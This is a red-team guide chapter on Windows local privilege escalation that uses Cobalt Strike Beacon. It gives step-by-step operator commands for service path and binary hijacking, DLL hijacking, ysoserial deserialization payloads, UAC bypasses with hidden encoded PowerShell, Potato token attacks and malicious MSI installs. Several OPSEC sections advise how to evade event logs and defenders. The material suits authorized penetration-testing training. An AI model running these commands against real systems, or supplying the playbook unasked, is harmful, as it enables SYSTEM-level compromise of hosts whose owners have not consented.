# Host Privilege Escalation


Privilege escalation is the transition from a standard user context to local administrator or SYSTEM. It is often the single most critical step in a host-level attack chain — without elevation, credential access, elevated persistence, and many lateral movement techniques are unavailable. This chapter covers local privilege escalation vectors on Windows, from service misconfigurations to UAC bypasses, all within the context of Cobalt Strike Beacon operations.


---


## Account Groups and Privilege Levels


Three account groups are relevant to privilege escalation on Windows.

| Account Group | Description |
| --- | --- |
| Standard Users | Low-privilege accounts without permissions to access or modify anything outside their own files |
| Local Administrators | Members of the local `Administrators` group with Full Control over most objects on the computer |
| Service Accounts | Built-in accounts used by the Service Control Manager (SCM) to run Windows services |

### Service Accounts

| Account | Local Privileges | Network Authentication |
| --- | --- | --- |
| `NT AUTHORITY\LOCAL SERVICE` | Minimum privileges | Anonymous credentials |
| `NT AUTHORITY\NETWORK SERVICE` | Minimum privileges | Computer account credentials |
| `NT AUTHORITY\SYSTEM` | Full Control (sometimes exceeds Administrators) | Computer account credentials |

These accounts do not appear in `net user` output. Their privileges derive from User Rights Assignments rather than local group membership.

### User Rights Assignments

| Category | Description | Example |
| --- | --- | --- |
| Logon Rights | Control how and where an account can log in | `SeBatchLogonRight` allows batch-queue logon via Task Scheduler |
| Privileges | Control access to objects, can override explicit permissions | `SeBackupPrivilege` allows reading any file regardless of ACL |

`SeImpersonatePrivilege`, commonly held by web and SQL server service accounts, is directly abusable for SYSTEM access via Potato attacks.


---


## Windows Service Misconfigurations


Windows services are applications that run in the background, often as SYSTEM. They represent one of the largest local attack surfaces because misconfigurations in their paths, permissions, or binaries allow a standard user to hijack execution.

| Property | Description |
| --- | --- |
| Binary Path | Path to the service executable |
| Startup Type | `Automatic`, `Manual`, or `Disabled` |
| Log On As | The user account the service runs as |
| Dependencies | Other services this service depends on |

Services have their own ACLs controlling which users can modify, start, or stop them.

### Enumeration

```
sc_enum
run wmic service get name, pathname
run sc qc [ServiceName]
```

Run SharpUp to audit for common service misconfigurations:

```
execute-assembly C:\Tools\SharpUp\SharpUp\bin\Release\SharpUp.exe audit
```


---


## Unquoted Service Paths


Unquoted service path exploitation occurs when a service binary path contains spaces and is not enclosed in quotation marks. `CreateProcess` interprets spaces in unquoted paths as terminators, attempting multiple candidate paths before finding the real executable.

For example, the unquoted path `C:\Program Files\Bad Windows Service\Service Executable\BadWindowsService.exe` is interpreted as:

| Order | Candidate Path |
| --- | --- |
| 1 | `C:\Program.exe` |
| 2 | `C:\Program Files\Bad.exe` |
| 3 | `C:\Program Files\Bad Windows.exe` |
| 4 | `C:\Program Files\Bad Windows Service\Service.exe` |
| 5 | `C:\Program Files\Bad Windows Service\Service Executable\BadWindowsService.exe` |

Exploitation requires two conditions: the service path is unquoted with spaces, and you have write access to a directory at a candidate path.

### Exploitation

Identify unquoted service paths:

```
execute-assembly C:\Tools\SharpUp\SharpUp\bin\Release\SharpUp.exe audit UnquotedServicePath
```

Verify write access to a candidate directory:

```
cacls "C:\Program Files\Bad Windows Service"
```

Upload and trigger:

```
cd C:\Program Files\Bad Windows Service
upload C:\Payloads\dns_x64.svc.exe
mv dns_x64.svc.exe Service.exe
sc_stop BadWindowsService
sc_start BadWindowsService
connect localhost 4444
```

### OPSEC

- Service payloads must be `.svc.exe` binaries — they need to implement the Service Control Manager interface or the service will crash after roughly 30 seconds.
- Overwriting `C:\Program.exe` is highly visible. Prefer deeper path candidates closer to the legitimate binary.
- Clean up by deleting the dropped binary and restoring normal service operation after obtaining access.


---


## PATH Environment Variable Hijacking


PATH variable hijacking occurs when directories writable by standard users appear in the system `PATH` before core Windows directories. Software installers frequently prepend their own paths, and directories created in the system root (`C:\`) are writable by standard users by default.

| Scope | Registry Key | Writable By |
| --- | --- | --- |
| User | `HKCU\Environment` | Current user |
| Machine | `HKLM\System\CurrentControlSet\Control\Session Manager\Environment` | Administrators only |

### Exploitation

Inspect the PATH for non-default directories:

```
env
```

Check permissions on suspicious directories:

```
cacls C:\Python313\Scripts\
```

Identify which executables the target service calls by relative name (reverse with Ghidra, IDA Free, dotPeek, or dnSpy). Drop a payload with the same filename:

```
cd C:\Python313\Scripts
upload C:\Payloads\dns_x64.exe
mv dns_x64.exe timeout.exe
```

### CACLS Permission Key

| Letter | Permission |
| --- | --- |
| `F` | Full Control |
| `C` | Read, Write, Execute, Delete |
| `R` | Read and Execute |
| `W` | Write |


---


## Search Order Hijacking


Search order hijacking exploits the order in which Windows APIs resolve executable paths. Different APIs follow different search orders.

| Search Order | Directory |
| --- | --- |
| 1 | The executing directory (where the calling binary resides) |
| 2 | The current working directory |
| 3 | The System32 directory |
| 4 | The 16-bit System directory |
| 5 | The Windows directory |
| 6 | Directories in the PATH variable |

If the executing directory is writable, an adversary can place a binary there that will be found before the legitimate copy in System32.

### Exploitation

Identify the service's executing directory and check if it's writable:

```
sc_enum
cacls "C:\Program Files\Bad Windows Service\Service Executable"
```

Drop a payload named after the target executable:

```
cd C:\Program Files\Bad Windows Service\Service Executable
upload C:\Payloads\dns_x64.exe
mv dns_x64.exe cmd.exe
```


---


## Weak Service Permissions


Service ACLs may grant standard users the ability to reconfigure a service. If a user has `ChangeConfig`, `Start`, and `Stop` rights, they can point the service at a different binary.

### Exploitation

Identify modifiable services:

```
execute-assembly C:\Tools\SharpUp\SharpUp\bin\Release\SharpUp.exe audit ModifiableServices
```

Inspect ACLs:

```
powershell-import C:\Tools\Get-ServiceAcl.ps1
powershell Get-ServiceAcl -Name VulnService2 | select -expand Access
```

Reconfigure and restart:

```
upload C:\Payloads\tcp-local_x64.svc.exe
run sc config VulnService2 binPath= C:\Temp\tcp-local_x64.svc.exe
run sc stop VulnService2
run sc start VulnService2
connect localhost 4444
```

Restore the original binary path after obtaining access:

```
run sc config VulnService2 binPath= \"\"C:\Program Files\Vulnerable Services\Service 2.exe\"\"
```

### Weak Registry Permissions

Service configuration lives in `HKLM\SYSTEM\CurrentControlSet\Services`. If a weak ACE is granted on a service's registry key, the binary path can be modified through the registry.

```
powerpick Get-Acl -Path HKLM:\SYSTEM\CurrentControlSet\Services\BadWindowsService | fl
```

### OPSEC

- The space after `binPath=` in `sc config` is mandatory. Omitting it causes a silent failure.
- Changing a service binary path is logged (Event ID 7040). Restore the original path immediately after exploitation.


---


## Weak Service Binary Permissions


When the service binary itself has a weak ACE (e.g., `Modify` or `Full Control` for `BUILTIN\Users`), the adversary can overwrite it directly with a payload.

### Exploitation

Check permissions and back up the original:

```
cacls "C:\Program Files\Vulnerable Services\Service Executable\BadWindowsService.exe"
download BadWindowsService.exe
```

Stop the service, replace, and start:

```
sc_stop BadWindowsService
upload C:\Payloads\BadWindowsService.exe
sc_start BadWindowsService
connect localhost 4444
```

### OPSEC

- This is destructive — the original binary is completely replaced. Always download a backup first.
- The binary cannot be replaced while the service is running. The service must be stopped first.


---


## DLL Search Order Hijacking


DLL search order hijacking exploits the fact that applications reference DLLs by name rather than full path. Windows resolves the location using a defined search order.

| Search Order | Directory |
| --- | --- |
| 1 | The executing directory |
| 2 | The System32 directory |
| 3 | The 16-bit System directory |
| 4 | The Windows directory |
| 5 | The current working directory |
| 6 | Directories in the PATH variable |

If a service loads a DLL via `LoadLibrary` with a relative path and the executing directory is writable, a Beacon DLL placed there will be found first.

### Exploitation

Identify the service's executing directory and verify the DLL is not already present there:

```
ls "C:\Program Files\Bad Windows Service\Service Executable"
```

Verify write access:

```
cacls "C:\Program Files\Bad Windows Service\Service Executable"
```

Upload a Beacon DLL with the target DLL name:

```
cd C:\Program Files\Bad Windows Service\Service Executable
upload C:\Payloads\dns_x64.dll
mv dns_x64.dll BadDll.dll
```

### OPSEC

- DLL hijacking does not require stopping the service if the DLL is loaded dynamically on a loop.
- Use Process Monitor or API Monitor during reconnaissance to identify which DLLs a process attempts to load and from where.
- Reverse the target application to understand its DLL loading behavior before deploying.


---


## Software Vulnerabilities


Applications running in an elevated context may contain traditional vulnerabilities such as buffer overflows, command injection, or deserialization of untrusted data. Exploiting these from a user context results in privilege escalation.

A common example is .NET deserialization — if a service reads and deserializes data from an untrusted location using `BinaryFormatter`, a malicious blob can execute code upon deserialization.

### Exploitation

Generate a deserialization payload:

```
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "powershell -nop -ep bypass -enc [BASE64]" -o raw --outputpath=C:\Payloads\data.bin
```

Upload to the expected input location:

```
cd C:\Temp
upload C:\Payloads\data.bin
```

### OPSEC

- Deserialization exploits execute code inline within the vulnerable process. A crash may alert defenders.
- Review the application binary with a decompiler to confirm the vulnerability before deploying a payload.


---


## UAC Bypass


User Account Control gates access to high integrity. Even local administrators run at medium integrity by default. Administrative actions require explicit consent through a UAC prompt.

| Integrity Level | Description |
| --- | --- |
| Low | Sandboxed processes (browser tabs) |
| Medium | Default for all user processes, including local administrators |
| High | Elevated administrator context (post-UAC consent) |
| System | OS kernel and core services |

A UAC bypass allows a medium-integrity process to spawn a high-integrity process without triggering a consent prompt. Cobalt Strike provides two mechanisms:

| Command | Syntax | Purpose |
| --- | --- | --- |
| `elevate` | `elevate [exploit] [listener]` | Spawns a new Beacon in high integrity |
| `runasadmin` | `runasadmin [exploit] [command] [args]` | Runs any command in high integrity |

### Available Exploits

| Name | Type | Description |
| --- | --- | --- |
| `uac-schtasks` | Both | Bypass via `schtasks.exe` (SilentCleanup) |
| `uac-token-duplication` | Both | Bypass via token duplication |
| `uac-cmstplua` | Elevator | Bypass via CMSTPLUA COM interface |
| `uac-eventvwr` | Elevator | Bypass via `eventvwr.exe` |
| `uac-wscript` | Elevator | Bypass via `wscript.exe` |

### Exploitation

Verify current integrity level:

```
shell whoami /groups
```

List available exploits:

```
elevate
runasadmin
```

Spawn a high-integrity Beacon:

```
elevate uac-schtasks tcp-local
```

Run an arbitrary command as admin:

```
runasadmin uac-cmstplua powershell -nop -w hidden -enc [BASE64]
```

### OPSEC

- UAC bypasses that write to disk (schtasks-based) leave artifacts. Prefer COM-based bypasses like `uac-cmstplua` when available.
- High integrity is required for credential dumping, so a UAC bypass is often the first step after confirming local admin group membership.
- Operators can add custom UAC bypasses via Aggressor scripts supporting PowerShell, .NET, reflective DLL, and BOF implementations.


---


## Potato Attacks (SeImpersonatePrivilege Abuse)


Service accounts with `SeImpersonatePrivilege` can impersonate any token they can obtain a handle to. Potato attacks trick a SYSTEM-level service into authenticating to a controlled listener, capture the resulting token, and impersonate it.

### Common Variants

| Tool | Technique | Requirements |
| --- | --- | --- |
| Sweet Potato | Multiple techniques combined | `SeImpersonatePrivilege` or `SeAssignPrimaryTokenPrivilege` |
| Juicy Potato | BITS CLSID abuse | `SeImpersonatePrivilege`, Windows < Server 2019 |
| Rogue Potato | RPC OXID resolver redirect | `SeImpersonatePrivilege` |
| Print Spoofer | Named pipe impersonation via Print Spooler | `SeImpersonatePrivilege` |
| God Potato | DCOM OXID resolver | `SeImpersonatePrivilege`, broad Windows version support |

### Exploitation

Check for the privilege:

```
shell whoami /priv
```

If `SeImpersonatePrivilege` is `Enabled`, use Sweet Potato or the appropriate variant:

```
execute-assembly C:\Tools\SweetPotato.exe -p C:\Payloads\beacon_x64.exe
```

Or use PrintSpoofer:

```
execute-assembly C:\Tools\PrintSpoofer.exe -c "C:\Payloads\beacon_x64.exe"
```

### OPSEC

- Potato attacks are well-documented and heavily monitored. Newer variants (God Potato) work on modern Windows versions where older ones fail.
- The attack creates a named pipe and manipulates RPC/COM traffic, which generates network and system events.
- Only works from service account contexts — standard user accounts do not hold `SeImpersonatePrivilege`.


---


## AlwaysInstallElevated


When both the machine and user `AlwaysInstallElevated` registry values are set to `1`, MSI packages install with SYSTEM privileges regardless of who runs them. This is a straightforward privesc that simply requires generating a malicious MSI.

### Check

```
reg query x64 HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer
reg query x64 HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer
```

Both must have `AlwaysInstallElevated` set to `1`.

### Exploitation

Generate a malicious MSI with `msfvenom` or a custom MSI builder, then install:

```
shell msiexec /i C:\Payloads\beacon.msi /q /n
```

### OPSEC

- This GPO setting is uncommon in production environments but appears in misconfigured deployments and lab setups.
- MSI installation generates Windows Installer event logs and potentially triggers application whitelisting controls.


---


## General OPSEC Considerations


- Stopping and starting services generates event logs (7036, 7045). Prefer waiting for a reboot over manual service restarts when possible.
- Standard users cannot stop or start services by default. Many service-based exploits require waiting for a system reboot to trigger execution.
- SharpUp's `audit` command is a single point of discovery for most service misconfigurations. Run it early.
- Always restore original service binaries and configurations after exploitation to avoid breaking functionality and alerting defenders.
- Document all privilege escalation artifacts (dropped files, modified registry keys, service config changes) for cleanup at engagement end.
